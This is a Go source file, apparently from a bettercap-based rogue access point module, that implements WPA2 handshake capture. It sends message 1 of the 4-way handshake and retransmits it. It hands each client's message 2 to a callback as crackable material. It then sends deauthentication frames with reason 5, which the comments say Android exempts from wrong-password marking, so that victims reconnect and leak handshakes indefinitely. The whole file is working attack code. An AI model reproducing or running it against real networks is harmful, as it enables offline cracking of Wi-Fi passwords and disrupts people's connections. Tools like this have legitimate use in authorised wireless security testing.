package rogue

import (
	"crypto/rand"
	"net"
	"time"

	"github.com/bettercap/bettercap/v2/packets"

	"github.com/gopacket/gopacket"
	"github.com/gopacket/gopacket/layers"
)

// WithCaptureInfo parses raw frame bytes and sets capture metadata so the
// packet can be written to pcap files.
func WithCaptureInfo(raw []byte) gopacket.Packet {
	pkt := gopacket.NewPacket(raw, layers.LayerTypeRadioTap, gopacket.DecodeOptions{Lazy: false, NoCopy: true})
	pkt.Metadata().CaptureInfo.Length = len(raw)
	pkt.Metadata().CaptureInfo.CaptureLength = len(raw)
	pkt.Metadata().CaptureInfo.Timestamp = time.Now()
	return pkt
}

// sendM1 builds and sends message 1 of the 4-way handshake to a freshly
// associated client.
func (ap *RogueAP) sendM1(cl *clientState) {
	ap.mu.RLock()
	inFlight := cl.m1 != nil && !cl.gotM2 && time.Since(cl.lastM1) < 2*time.Second
	ap.mu.RUnlock()
	if inFlight {
		// re-association while an M1 is still unanswered: keep the attempt,
		// the retransmitter is already resending it — a fresh anonce would
		// invalidate the M2 the client is about to send
		return
	}

	anonce := make([]byte, 32)
	if _, err := rand.Read(anonce); err != nil {
		ap.debug("could not generate anonce: %v", err)
		return
	}

	ap.mu.Lock()
	cl.anonce = anonce
	cl.replay++
	replay := cl.replay
	cl.lastM1 = time.Now()
	ap.mu.Unlock()

	err, raw := packets.NewDot11EAPOLM1(ap.cfg.BSSID, cl.mac, anonce, replay, ap.nextSeq())
	if err != nil {
		ap.debug("could not build M1: %v", err)
		return
	}

	cl.m1 = WithCaptureInfo(raw)

	ap.deliverToClient(cl.mac, raw)
	ap.m1Retransmit(cl, raw)
}

// m1Retransmit resends M1 a few times until the client's M2 arrives, the
// attempt is superseded by a new one, or the AP stops. Raw injection has no
// PHY-level retransmission and the client has no reason to retrigger us:
// without this, one lost frame silently costs the whole association.
func (ap *RogueAP) m1Retransmit(cl *clientState, raw []byte) {
	ap.mu.Lock()
	cl.m1Gen++
	cl.gotM2 = false
	gen := cl.m1Gen
	ap.mu.Unlock()

	ap.wg.Add(1)
	go func() {
		defer ap.wg.Done()
		for i := 0; i < 5; i++ {
			select {
			case <-ap.done:
				return
			case <-time.After(400 * time.Millisecond):
			}
			ap.mu.RLock()
			stop := cl.m1Gen != gen || cl.gotM2 || !cl.assoc
			ap.mu.RUnlock()
			if stop {
				return
			}
			ap.debug("retransmitting M1 to %s", cl.mac)
			ap.deliverToClient(cl.mac, raw)
		}
	}()
}

// handleM2 processes message 2 of the 4-way handshake: with a full
// authenticator running for the client (w2 state), continue to M3; otherwise
// notify the handshake callback with the crackable half-handshake material.
func (ap *RogueAP) handleM2(from net.HardwareAddr, packet gopacket.Packet, key *layers.EAPOLKey) {
	ap.mu.RLock()
	cl, found := ap.clients[from.String()]
	ap.mu.RUnlock()
	if !found || cl.m1 == nil {
		return
	}

	ap.mu.Lock()
	cl.gotM2 = true
	ap.mu.Unlock()

	ap.debug("got M2 from %s (snonce:%x mic:%x)", from, key.Nonce, key.MIC)

	if ap.cfg.OnHandshake != nil {
		ap.cfg.OnHandshake(from, cl.m1, packet)
	}

	if cl.w2 != nil {
		// full authenticator (known password, pool creds, SAE/OWE/TLV PMK):
		// continue to M3
		ap.wpa2HandleM2(from, packet, key)
		return
	}

	// capture mode: kick the client off with a soft deauth so it comes back
	// with a fresh M2 instead of stalling on our missing M3
	ap.softDeauth(cl)
}

// softDeauth sends the client a deauthentication with reason 5 (AP busy) a
// beat after a captured M2. Android explicitly excludes AP-sent reason 5
// from wrong-password marking (NativeUtil), so the client re-associates and
// offers another M2 forever — no BSSID blocklist, no 3-strike permanent
// auto-join disable.
func (ap *RogueAP) softDeauth(cl *clientState) {
	if !ap.cfg.SoftDeauth {
		return
	}
	ap.mu.Lock()
	if time.Since(cl.lastSoft) < 5*time.Second {
		ap.mu.Unlock()
		return
	}
	cl.lastSoft = time.Now()
	ap.mu.Unlock()

	if err, frame := packets.NewDot11DeauthReason(cl.mac, ap.cfg.BSSID, ap.cfg.BSSID, ap.nextSeq(), 5); err == nil {
		ap.deliverToClient(cl.mac, frame)
	}
}
